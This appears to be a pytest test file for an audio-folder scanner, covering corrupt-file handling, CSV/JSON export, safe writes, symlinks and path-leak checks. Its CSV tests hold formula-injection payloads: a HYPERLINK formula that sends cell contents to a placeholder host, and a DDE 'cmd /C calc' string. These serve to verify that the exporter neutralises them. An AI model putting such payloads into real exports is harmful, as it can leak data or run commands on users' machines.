import csv
import io
import json
import os
import shutil
from pathlib import Path

import pytest

import audio_workbench.scan as scan_module
from audio_workbench.export import CSV_COLUMNS, csv_to_records, read_csv, scan_to_csv, scan_to_json, write_text
from audio_workbench.media import MediaToolError, tool_version
from audio_workbench.probe import FORMAT_EXTENSIONS, ProbeError
from audio_workbench.scan import (
    DEFAULT_EXTENSIONS,
    ScanError,
    ScanRecord,
    ScanReport,
    scan_folder,
    summarise,
)

from conftest import ffmpeg
from wavefiles import fmt_extensible, riff_wave


@pytest.fixture
def folder(tmp_path, media):
    root = tmp_path / "library"
    (root / "nested").mkdir(parents=True)
    shutil.copy(media["mono_s16"], root / "a_tone.wav")
    shutil.copy(media["mono_s16"], root / "b_duplicate.wav")  # exact duplicate
    shutil.copy(media["garbage"], root / "c_corrupt.wav")
    shutil.copy(media["mp3_named_wav"], root / "d_mislabelled.wav")
    shutil.copy(media["flac"], root / "nested" / "e_nested.flac")
    (root / "notes.txt").write_text("not audio")  # ignored: not a media extension
    return root


def test_non_recursive_scan_continues_after_corrupt_file(folder):
    report = scan_folder(folder)
    paths = [r.relative_path for r in report.files]
    assert paths == ["a_tone.wav", "b_duplicate.wav", "c_corrupt.wav", "d_mislabelled.wav"]
    by = {r.relative_path: r for r in report.files}
    assert by["c_corrupt.wav"].status == "error" and by["c_corrupt.wav"].error
    assert by["d_mislabelled.wav"].status == "ok"  # failure before it did not stop the batch
    assert "extension_mismatch" in by["d_mislabelled.wav"].warnings
    assert report.summary.error_count == 1 and report.summary.ok_count == 3


def test_recursive_scan_requires_opt_in(folder):
    report = scan_folder(folder, recursive=True)
    assert "nested/e_nested.flac" in [r.relative_path for r in report.files]


def test_duplicates_by_hash(folder):
    report = scan_folder(folder)
    assert report.summary.duplicate_groups == [["a_tone.wav", "b_duplicate.wav"]]


def test_deep_scan_reports_decoded_duration(folder):
    report = scan_folder(folder, deep=True)
    tone = next(r for r in report.files if r.relative_path == "a_tone.wav")
    assert tone.decoded_duration_seconds == pytest.approx(2.0)


def test_cancellation_keeps_completed_records(folder):
    seen = []
    report = scan_folder(folder, on_record=lambda i, r: seen.append(r), should_cancel=lambda: len(seen) >= 2)
    assert len(report.files) == 2


def test_csv_round_trip(folder):
    report = scan_folder(folder, recursive=True)
    text = scan_to_csv(report)
    assert csv_to_records(text) == report.files


def test_json_is_valid_and_has_no_absolute_paths(folder):
    report = scan_folder(folder, recursive=True)
    text = scan_to_json(report)
    data = json.loads(text)
    assert data["schema_version"] == "1.1"
    assert data["summary"]["file_count"] == 5
    assert str(folder) not in text
    assert str(folder) not in scan_to_csv(report)


# --------------------------------------------------------------------------- #
# "ok" never covers a file that is not
# --------------------------------------------------------------------------- #


def flac_with_destroyed_audio(media, out: Path) -> Path:
    """A FLAC whose header is intact and whose audio frames are all zeros."""
    data = media["flac"].read_bytes()
    out.write_bytes(data[:200] + bytes(len(data) - 200))
    return out


def test_deep_scan_marks_undecodable_file_as_error(tmp_path, media):
    shutil.copy(media["mono_s16"], tmp_path / "a_good.wav")
    flac_with_destroyed_audio(media, tmp_path / "b_destroyed.flac")
    shutil.copy(media["mono_s16"], tmp_path / "c_good.wav")

    shallow = {r.relative_path: r for r in scan_folder(tmp_path).files}
    assert shallow["b_destroyed.flac"].status == "ok"  # the header alone is readable: only --deep can tell

    report = scan_folder(tmp_path, deep=True)
    by = {r.relative_path: r for r in report.files}
    assert by["b_destroyed.flac"].status == "error"
    assert by["b_destroyed.flac"].error
    assert by["a_good.wav"].status == by["c_good.wav"].status == "ok"
    assert (report.summary.ok_count, report.summary.error_count) == (2, 1)
    # The limitation that explains the shallow "ok" is stated in the report itself.
    assert any("deep" in text and "ok" in text for text in report.limitations)


def test_deep_check_that_cannot_run_is_an_error_not_ok(tmp_path, media, monkeypatch):
    shutil.copy(media["mono_s16"], tmp_path / "a.wav")

    def broken(*args, **kwargs):
        raise RuntimeError(f"decoder fell over reading {tmp_path / 'a.wav'}")

    monkeypatch.setattr("audio_workbench.scan.compute_waveform", broken)
    record = scan_folder(tmp_path, deep=True).files[0]
    assert record.status == "error"
    assert "deep_check_failed" in record.warnings
    assert "could not run" in record.error
    assert str(tmp_path) not in record.error


def test_truncated_wav_is_an_error_without_deep(tmp_path, media):
    data = media["mono_s16"].read_bytes()
    (tmp_path / "cut.wav").write_bytes(data[: len(data) // 2])
    record = scan_folder(tmp_path).files[0]
    assert record.status == "error"
    assert "truncated_data" in record.warnings
    assert "truncated" in record.error


def test_file_without_audio_is_an_error(tmp_path, media):
    ffmpeg("-f", "lavfi", "-i", "color=c=black:s=32x32:d=1", "-c:v", "mpeg4", str(tmp_path / "silent.mkv"))
    record = scan_folder(tmp_path).files[0]
    assert record.status == "error" and "no_audio_stream" in record.warnings


# --------------------------------------------------------------------------- #
# File names
# --------------------------------------------------------------------------- #


def non_utf8_file(folder: Path, media) -> bytes:
    name = os.fsencode(folder) + b"/caf\xe9.wav"
    try:
        with open(name, "wb") as fh:
            fh.write(media["mono_s16"].read_bytes())
    except (OSError, UnicodeError):
        pytest.skip("this file system does not accept file names that are not UTF-8")
    return name


def test_non_utf8_file_name_survives_scan_and_both_exports(tmp_path, media):
    root = tmp_path / "lib"
    root.mkdir()
    non_utf8_file(root, media)
    shutil.copy(media["mono_s16"], root / "plain.wav")

    report = scan_folder(root)
    assert [r.relative_path for r in report.files] == ["caf\\xe9.wav", "plain.wav"]
    assert all(r.status == "ok" for r in report.files)
    assert "file_name_not_utf8" in report.files[0].warnings

    csv_text, json_text = scan_to_csv(report), scan_to_json(report)
    csv_text.encode("utf-8"), json_text.encode("utf-8")  # used to raise UnicodeEncodeError
    write_text(tmp_path / "out.csv", csv_text)
    write_text(tmp_path / "out.json", json_text)
    assert read_csv(tmp_path / "out.csv") == report.files
    assert json.loads((tmp_path / "out.json").read_text(encoding="utf-8"))["files"][0]["relative_path"] == "caf\\xe9.wav"


def test_relative_path_keeps_control_characters_as_data(tmp_path, media):
    name = "esc\x1b[31mred.wav"
    shutil.copy(media["mono_s16"], tmp_path / name)
    report = scan_folder(tmp_path)
    assert report.files[0].relative_path == name  # exact in the data; the CLI escapes it for display
    assert csv_to_records(scan_to_csv(report)) == report.files


# --------------------------------------------------------------------------- #
# CSV: formula injection, CR/LF, long cells
# --------------------------------------------------------------------------- #

FORMULA_LIKE = [
    '=HYPERLINK("http://example.invalid/?"&A1,"click")',
    "+1+1",
    "-2+3",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "\t=1+1",
    "\r=1+1",
    "'=already quoted",
    "''=twice",
    "'-1",
]
HARMLESS = ["'Round Midnight", "it's", "a=b", "3-2", "e-mail@example.invalid", "'", ""]


def report_of(*records: ScanRecord) -> ScanReport:
    return ScanReport(summary=summarise(list(records)), files=list(records))


def cells(text: str) -> list[list[str]]:
    return list(csv.reader(io.StringIO(text, newline="")))


@pytest.mark.parametrize("field", ["relative_path", "error", "title", "artist", "album", "channel_layout"])
def test_no_csv_cell_starts_a_formula(field):
    records = [
        ScanRecord(**{"relative_path": f"f{i}.wav", "status": "ok", field: value})
        for i, value in enumerate(FORMULA_LIKE)
    ]
    text = scan_to_csv(report_of(*records))
    for row in cells(text)[1:]:
        for cell in row:
            assert not cell.startswith(("=", "+", "-", "@", "\t", "\r")), cell
    assert csv_to_records(text) == records


def test_formula_guard_covers_the_warnings_column():
    record = ScanRecord(relative_path="a.wav", status="ok", warnings=["=cmd", "x"])
    text = scan_to_csv(report_of(record))
    assert "\"'=cmd;x\"" in text
    assert csv_to_records(text) == [record]


def test_formula_guard_is_reversible_and_leaves_ordinary_text_alone():
    records = [
        ScanRecord(relative_path=f"f{i}.wav", status="ok", title=value or None)
        for i, value in enumerate(FORMULA_LIKE + HARMLESS)
    ]
    text = scan_to_csv(report_of(*records))
    assert csv_to_records(text) == records
    assert "\"'Round Midnight\"" in text and "\"''Round" not in text  # no needless apostrophe


def test_numbers_are_not_quoted_or_guarded():
    record = ScanRecord(relative_path="a.wav", status="ok", size_bytes=12, duration_seconds=-0.0, artwork=False)
    row = dict(zip(*cells(scan_to_csv(report_of(record)))))
    assert row["size_bytes"] == "12" and row["duration_seconds"] == "-0.0" and row["artwork"] == "False"
    assert csv_to_records(scan_to_csv(report_of(record))) == [record]


def test_csv_file_round_trip_keeps_cr_and_lf_inside_cells(tmp_path):
    record = ScanRecord(
        relative_path="new\nline\r.wav", status="error", error="one\r\ntwo\rthree\nfour", title="a,b\"c\"", artist="\r"
    )
    out = tmp_path / "scan.csv"
    write_text(out, scan_to_csv(report_of(record)))
    assert read_csv(out) == [record]
    assert b"one\r\ntwo\rthree\nfour" in out.read_bytes()  # written without newline translation


def test_csv_round_trip_with_a_very_long_cell():
    record = ScanRecord(relative_path="a.wav", status="ok", title="x" * 200_000)  # above csv's 131072 default
    before = csv.field_size_limit()
    assert csv_to_records(scan_to_csv(report_of(record))) == [record]
    assert csv.field_size_limit() == before  # the global limit is restored


def test_csv_reader_ignores_columns_it_does_not_know():
    record = ScanRecord(relative_path="a.wav", status="ok", sample_rate_hz=8000)
    header, row = scan_to_csv(report_of(record)).splitlines()
    assert csv_to_records(f'{header},"from_a_newer_version"\n{row},"x"\n') == [record]


def test_new_csv_columns_are_appended_after_the_original_ones():
    assert CSV_COLUMNS[:22] == [
        "relative_path", "status", "error", "size_bytes", "sha256", "container", "codec", "compression",
        "sample_rate_hz", "channels", "channel_layout", "stored_bit_depth", "decoder_sample_format", "bitrate_bps",
        "duration_seconds", "decoded_duration_seconds", "extension_check", "artwork", "title", "artist", "album",
        "warnings",
    ]
    assert CSV_COLUMNS[22:] == ["kind", "bitrate_source", "valid_bits_per_sample", "duration_is_estimate"]


def test_error_text_is_bounded(tmp_path, media, monkeypatch):
    shutil.copy(media["mono_s16"], tmp_path / "a.wav")

    def noisy(*args, **kwargs):
        raise ProbeError("x" * 50_000)

    monkeypatch.setattr("audio_workbench.scan.probe_file", noisy)
    record = scan_folder(tmp_path).files[0]
    assert record.status == "error" and len(record.error) <= 2001


# --------------------------------------------------------------------------- #
# write_text
# --------------------------------------------------------------------------- #


def test_write_text_refuses_to_replace_an_existing_file(tmp_path):
    out = tmp_path / "report.json"
    out.write_text("precious")
    with pytest.raises(FileExistsError) as excinfo:
        write_text(out, "new")
    assert str(tmp_path) not in str(excinfo.value)
    assert out.read_text() == "precious"
    write_text(out, "new", overwrite=True)
    assert out.read_text() == "new"
    assert os.listdir(tmp_path) == ["report.json"]  # no temporary file is left behind


def test_write_text_does_not_follow_a_dangling_link_without_overwrite(tmp_path):
    link = tmp_path / "report.csv"
    link.symlink_to(tmp_path / "elsewhere.wav")
    with pytest.raises(FileExistsError):
        write_text(link, "text")
    assert not (tmp_path / "elsewhere.wav").exists()


def test_failed_write_leaves_the_old_report_and_no_debris(tmp_path, monkeypatch):
    out = tmp_path / "report.json"
    out.write_text("previous report")

    def fail(src, dst):
        raise OSError(28, "No space left on device")

    monkeypatch.setattr("audio_workbench.export.os.replace", fail)
    with pytest.raises(OSError):
        write_text(out, "new report", overwrite=True)
    assert out.read_text() == "previous report"  # neither emptied nor half-written
    assert os.listdir(tmp_path) == ["report.json"]


def test_write_text_never_aborts_on_an_unencodable_character(tmp_path):
    write_text(tmp_path / "o.json", "bad \udce9 name")
    assert (tmp_path / "o.json").read_bytes() == b"bad \\udce9 name"


# --------------------------------------------------------------------------- #
# Which files are tried
# --------------------------------------------------------------------------- #


def test_default_extensions_cover_everything_the_probe_knows():
    known = set().union(*FORMAT_EXTENSIONS.values())
    assert known <= DEFAULT_EXTENSIONS
    assert {".mp2", ".dts", ".spx", ".adts", ".ec3", ".snd", ".3gp", ".asf", ".weba", ".m4r", ".dsf"} <= DEFAULT_EXTENSIONS
    assert ".txt" not in DEFAULT_EXTENSIONS and ".jpg" not in DEFAULT_EXTENSIONS


def test_skipped_files_are_counted_not_dropped_silently(tmp_path, media):
    ffmpeg("-f", "lavfi", "-i", "sine=d=1", "-c:a", "mp2", str(tmp_path / "broadcast.mp2"))
    shutil.copy(media["mono_s16"], tmp_path / "UPPER.WAV")
    shutil.copy(media["mono_s16"], tmp_path / ".hidden.wav")
    (tmp_path / "notes.txt").write_text("not audio")
    (tmp_path / "cover.jpg").write_bytes(b"\xff\xd8\xff")

    report = scan_folder(tmp_path)
    by = {r.relative_path: r for r in report.files}
    assert set(by) == {"UPPER.WAV", "broadcast.mp2"}
    assert by["broadcast.mp2"].status == "ok" and by["broadcast.mp2"].extension_check == "match"
    assert report.summary.skipped_by_extension_count == 2
    assert report.summary.skipped_hidden_count == 1

    everything = scan_folder(tmp_path, all_files=True)
    assert {r.relative_path for r in everything.files} == {"UPPER.WAV", "broadcast.mp2", "notes.txt", "cover.jpg"}
    assert everything.summary.skipped_by_extension_count == 0


needs_permissions = pytest.mark.skipif(
    not hasattr(os, "geteuid") or os.geteuid() == 0, reason="needs POSIX permissions and a non-root user"
)


@needs_permissions
def test_unreadable_sub_folder_gets_a_row_and_the_scan_continues(tmp_path, media):
    root = tmp_path / "lib"
    (root / "b_locked").mkdir(parents=True)
    (root / "c_open").mkdir()
    shutil.copy(media["mono_s16"], root / "a.wav")
    shutil.copy(media["mono_s16"], root / "b_locked" / "inside.wav")
    shutil.copy(media["mono_s16"], root / "c_open" / "z.wav")
    os.chmod(root / "b_locked", 0)
    try:
        report = scan_folder(root, recursive=True)
    finally:
        os.chmod(root / "b_locked", 0o755)
    by = {r.relative_path: r for r in report.files}
    assert list(by) == ["a.wav", "b_locked/", "c_open/z.wav"]
    locked = by["b_locked/"]
    assert (locked.status, locked.kind) == ("error", "folder")
    assert "cannot read folder" in locked.error and str(tmp_path) not in locked.error
    assert report.summary.unreadable_folder_count == 1
    assert (report.summary.ok_count, report.summary.error_count) == (2, 1)
    assert csv_to_records(scan_to_csv(report)) == report.files


@needs_permissions
def test_unreadable_root_folder_is_a_clear_error_not_an_empty_report(tmp_path):
    root = tmp_path / "private"
    root.mkdir()
    os.chmod(root, 0)
    try:
        with pytest.raises(ScanError) as excinfo:
            scan_folder(root)
    finally:
        os.chmod(root, 0o755)
    assert "cannot read folder 'private'" in str(excinfo.value)
    assert str(tmp_path) not in str(excinfo.value)


@pytest.mark.parametrize("recursive", [False, True])
def test_broken_links_and_special_files_are_reported_the_same_in_flat_and_recursive_scans(tmp_path, media, recursive):
    if not hasattr(os, "mkfifo"):
        pytest.skip("needs named pipes")
    shutil.copy(media["mono_s16"], tmp_path / "a.wav")
    (tmp_path / "b_broken.wav").symlink_to(tmp_path / "nowhere.wav")
    os.mkfifo(tmp_path / "c_pipe.wav")  # opening it for reading would block for ever
    (tmp_path / "d_folder_link.wav").symlink_to(tmp_path, target_is_directory=True)  # never followed
    by = {r.relative_path: r for r in scan_folder(tmp_path, recursive=recursive).files}
    assert list(by) == ["a.wav", "b_broken.wav", "c_pipe.wav"]
    assert by["b_broken.wav"].status == "error" and "broken symbolic link" in by["b_broken.wav"].error
    assert by["c_pipe.wav"].status == "error" and "not a regular file" in by["c_pipe.wav"].error
    assert by["a.wav"].status == "ok"


# --------------------------------------------------------------------------- #
# Missing tools
# --------------------------------------------------------------------------- #


def test_scan_stops_at_once_when_ffprobe_is_missing(folder, tmp_path, monkeypatch):
    monkeypatch.setenv("AWB_FFPROBE", str(tmp_path / "no-such-ffprobe"))
    seen = []
    with pytest.raises(MediaToolError) as excinfo:
        scan_folder(folder, on_record=lambda i, r: seen.append(r))
    assert "AWB_FFPROBE" in str(excinfo.value)
    assert seen == []  # not one misleading error row per file


def test_scan_says_how_to_install_when_ffprobe_is_not_on_path(folder, monkeypatch):
    monkeypatch.delenv("AWB_FFPROBE", raising=False)
    monkeypatch.setenv("PATH", "")
    with pytest.raises(MediaToolError, match="'ffprobe' was not found on PATH"):
        scan_folder(folder)


def test_deep_scan_stops_at_once_when_ffmpeg_is_missing(folder, tmp_path, monkeypatch):
    monkeypatch.setenv("AWB_FFMPEG", str(tmp_path / "no-such-ffmpeg"))
    with pytest.raises(MediaToolError, match="AWB_FFMPEG"):
        scan_folder(folder, deep=True)
    assert scan_folder(folder).summary.ok_count == 3  # a scan that does not decode does not need FFmpeg


# --------------------------------------------------------------------------- #
# Parallel scan, cancellation, report metadata
# --------------------------------------------------------------------------- #


def test_report_does_not_depend_on_the_number_of_jobs(folder, media):
    for i in range(12):
        shutil.copy(media["mono_s16"] if i % 3 else media["flac"], folder / f"m_{i:02d}.wav")
    seen: dict[int, list[tuple[int, str]]] = {1: [], 5: []}
    one = scan_folder(folder, recursive=True, deep=True, jobs=1, on_record=lambda i, r: seen[1].append((i, r.relative_path)))
    many = scan_folder(folder, recursive=True, deep=True, jobs=5, on_record=lambda i, r: seen[5].append((i, r.relative_path)))
    assert one.files == many.files
    assert one.summary == many.summary
    assert seen[1] == seen[5] == list(enumerate(r.relative_path for r in one.files))
    assert (one.parameters["jobs"], many.parameters["jobs"]) == (1, 5)
    assert not one.cancelled and not many.cancelled


def test_one_failing_file_does_not_stop_a_parallel_scan(folder, monkeypatch):
    real = scan_module.scan_file

    def flaky(path, root, **kwargs):
        if path.name == "b_duplicate.wav":
            raise ValueError(f"unexpected failure in {path}")
        return real(path, root, **kwargs)

    monkeypatch.setattr(scan_module, "scan_file", flaky)
    report = scan_folder(folder, jobs=4)
    by = {r.relative_path: r for r in report.files}
    assert list(by) == ["a_tone.wav", "b_duplicate.wav", "c_corrupt.wav", "d_mislabelled.wav"]
    assert by["b_duplicate.wav"].status == "error" and by["b_duplicate.wav"].error.startswith("ValueError")
    assert str(folder) not in by["b_duplicate.wav"].error
    assert by["a_tone.wav"].status == by["d_mislabelled.wav"].status == "ok"


@pytest.mark.parametrize("jobs", [1, 4])
def test_cancelled_scan_is_marked_partial_and_keeps_only_finished_files(folder, jobs):
    seen = []
    report = scan_folder(folder, jobs=jobs, on_record=lambda i, r: seen.append(r), should_cancel=lambda: len(seen) >= 2)
    assert report.cancelled is True
    assert [r.relative_path for r in report.files] == ["a_tone.wav", "b_duplicate.wav"]
    assert report.summary.file_count == 2
    assert scan_folder(folder, jobs=jobs).cancelled is False


def test_scan_report_names_engine_versions_method_and_limitations(folder):
    shallow = json.loads(scan_to_json(scan_folder(folder)))
    assert shallow["engine"] == "ffprobe"
    assert shallow["engine_version"] == tool_version("ffprobe") == shallow["tools"]["ffprobe"]
    assert set(shallow["tools"]) == {"ffprobe"}
    assert "FFprobe" in shallow["method"] and len(shallow["limitations"]) >= 3
    assert shallow["cancelled"] is False and shallow["created_at"]

    deep = json.loads(scan_to_json(scan_folder(folder, deep=True)))
    assert set(deep["tools"]) == {"ffprobe", "ffmpeg", "numpy"}
    assert deep["tools"]["ffmpeg"] == tool_version("ffmpeg")
    assert "ffmpeg" in deep["engine"]


def test_scan_record_says_where_the_bitrate_and_duration_come_from(tmp_path, media):
    shutil.copy(media["mono_s16"], tmp_path / "a.wav")
    ffmpeg("-f", "lavfi", "-i", "sine=d=2", "-c:a", "aac", "-f", "adts", str(tmp_path / "b.aac"))
    by = {r.relative_path: r for r in scan_folder(tmp_path).files}
    assert by["a.wav"].bitrate_source == "stream" and by["a.wav"].duration_is_estimate is False
    assert by["b.aac"].duration_is_estimate is True  # raw ADTS has no duration: FFprobe estimates it
    assert "duration_estimated" in by["b.aac"].warnings


# --------------------------------------------------------------------------- #
# Summary
# --------------------------------------------------------------------------- #


def test_summary_distributions_are_in_numeric_order_with_unknown_last():
    rates = [48000, 8000, None, 192000, 44100, 8000, 11025]
    records = [
        ScanRecord(relative_path=f"{i}.wav", status="ok", sample_rate_hz=rate, channels=ch, container=c)
        for i, (rate, ch, c) in enumerate(zip(rates, [2, 10, None, 1, 2, 1, 6], ["wav", "flac", None, "aiff", "wav", "wav", "wav"]))
    ]
    summary = summarise(records)
    assert list(summary.sample_rates_hz.items()) == [
        ("8000", 2), ("11025", 1), ("44100", 1), ("48000", 1), ("192000", 1), ("unknown", 1),
    ]
    assert list(summary.channel_counts) == ["1", "2", "6", "10", "unknown"]
    assert list(summary.containers) == ["aiff", "flac", "wav", "unknown"]


def test_unknown_rate_and_channels_are_null_in_the_scan_record(tmp_path, media):
    (tmp_path / "stub.flac").write_bytes(media["flac"].read_bytes()[:3])  # FFprobe prints rate "0", channels 0
    report = scan_folder(tmp_path)
    record = report.files[0]
    assert record.sample_rate_hz is None and record.channels is None
    assert "stream_parameters_unavailable" in record.warnings
    # A 3-byte stub is not an "ok" file: nothing about its audio could be read.
    assert record.status == "error" and "could not determine the sample rate" in record.error
    assert (report.summary.ok_count, report.summary.error_count) == (0, 1)
    assert '"sample_rate_hz": 0' not in scan_to_json(report)
    assert csv_to_records(scan_to_csv(report)) == report.files


# --------------------------------------------------------------------------- #
# Deep check of a stream that needs another decoder than FFmpeg selects
# --------------------------------------------------------------------------- #


def sixteen_in_32(path: Path, frames: int = 4800) -> Path:
    """0.1 s of WAVE_FORMAT_EXTENSIBLE audio: 16 valid bits in 32-bit samples (FFmpeg reads it as 16-bit)."""
    path.write_bytes(riff_wave(fmt_extensible(1, 48000, 32, 16), bytes(frames * 4)))
    return path


@pytest.fixture
def override_state(monkeypatch):
    """Set whether the decode step applies decoder_override, and restore the real answer afterwards."""

    def set_to(value):
        monkeypatch.setattr(scan_module, "decode_applies_override", lambda: value)

    return set_to


def test_deep_check_is_withheld_when_it_would_use_the_wrong_decoder(tmp_path, override_state):
    sixteen_in_32(tmp_path / "ext.wav")
    override_state(False)
    record = scan_folder(tmp_path, deep=True).files[0]
    assert record.duration_seconds == pytest.approx(0.1)
    # FFmpeg's own decoder choice gives 9,600 frames = 0.2 s for this 0.1 s file. That must never be printed.
    assert record.decoded_duration_seconds is None
    assert record.status == "error" and "deep_check_failed" in record.warnings
    assert "has to be decoded as 'pcm_s32le'" in record.error and "was not run" in record.error
    # Without --deep nothing is wrong with the file.
    assert scan_folder(tmp_path).files[0].status == "ok"


def test_deep_scan_of_16_in_32_never_reports_a_wrong_decoded_length(tmp_path):
    """Against the real decode step: either it applies the override (0.1 s) or the check is withheld."""
    sixteen_in_32(tmp_path / "ext.wav")
    record = scan_folder(tmp_path, deep=True).files[0]
    if scan_module.decode_applies_override():
        assert record.decoded_duration_seconds == pytest.approx(0.1)
        assert record.status == "ok"
    else:
        assert record.decoded_duration_seconds is None and "deep_check_failed" in record.warnings


def test_whether_the_decode_step_applies_the_override_is_read_from_the_decode_module(monkeypatch):
    probe = scan_module.decode_applies_override
    monkeypatch.setattr(scan_module._decode, "APPLIES_DECODER_OVERRIDE", True, raising=False)
    probe.cache_clear()
    assert probe() is True
    monkeypatch.setattr(scan_module._decode, "APPLIES_DECODER_OVERRIDE", False, raising=False)
    probe.cache_clear()
    assert probe() is False
    monkeypatch.delattr(scan_module._decode, "APPLIES_DECODER_OVERRIDE")
    probe.cache_clear()
    source = Path(scan_module._decode.__file__).read_text()
    assert probe() is ("decoder_override" in source)  # a decode step that never reads the field cannot apply it
    probe.cache_clear()


def test_ordinary_files_are_deep_checked_whatever_the_override_state(tmp_path, media, override_state):
    shutil.copy(media["mono_s16"], tmp_path / "a.wav")
    override_state(False)
    record = scan_folder(tmp_path, deep=True).files[0]
    assert record.status == "ok" and record.decoded_duration_seconds == pytest.approx(2.0)


# --------------------------------------------------------------------------- #
# Paths with control characters; files reached through links
# --------------------------------------------------------------------------- #


def test_folder_name_with_a_control_character_does_not_leak_the_path(tmp_path, media):
    root = tmp_path / "ctl\x01dir"
    (root / "sub\x1bdir").mkdir(parents=True)
    shutil.copy(media["garbage"], root / "x.wav")
    shutil.copy(media["garbage"], root / "sub\x1bdir" / "bell\x07.wav")
    report = scan_folder(root, recursive=True)
    assert [r.status for r in report.files] == ["error", "error"]
    assert all("Invalid data" in r.error for r in report.files)
    exported = scan_to_json(report) + scan_to_csv(report)
    # FFmpeg prints the control characters as "?", so the path has to be recognised in that spelling too.
    for spelling in (str(tmp_path), str(tmp_path.parent), "ctl?dir", "file:"):
        assert spelling not in exported
    # What is left of the path is the name relative to the scanned folder, as the report shows it.
    assert [r.error for r in report.files] == [
        "x.wav: Invalid data found when processing input",
        "subdir/bell.wav: Invalid data found when processing input",
    ]


def test_report_knows_which_files_the_scan_read(tmp_path, media):
    root = tmp_path / "music"
    root.mkdir()
    outside = tmp_path / "master.dat"
    shutil.copy(media["mono_s16"], outside)
    (root / "link.wav").symlink_to(outside)
    shutil.copy(media["mono_s16"], root / "a.wav")
    unrelated = tmp_path / "report.json"
    unrelated.write_text("{}")
    report = scan_folder(root)
    assert [r.relative_path for r in report.files] == ["a.wav", "link.wav"]
    assert report.was_read(outside) and report.was_read(root / "a.wav") and report.was_read(root / "link.wav")
    assert not report.was_read(unrelated) and not report.was_read(tmp_path / "not_there.json")
    assert "_input_ids" not in scan_to_json(report)  # bookkeeping, not part of the report
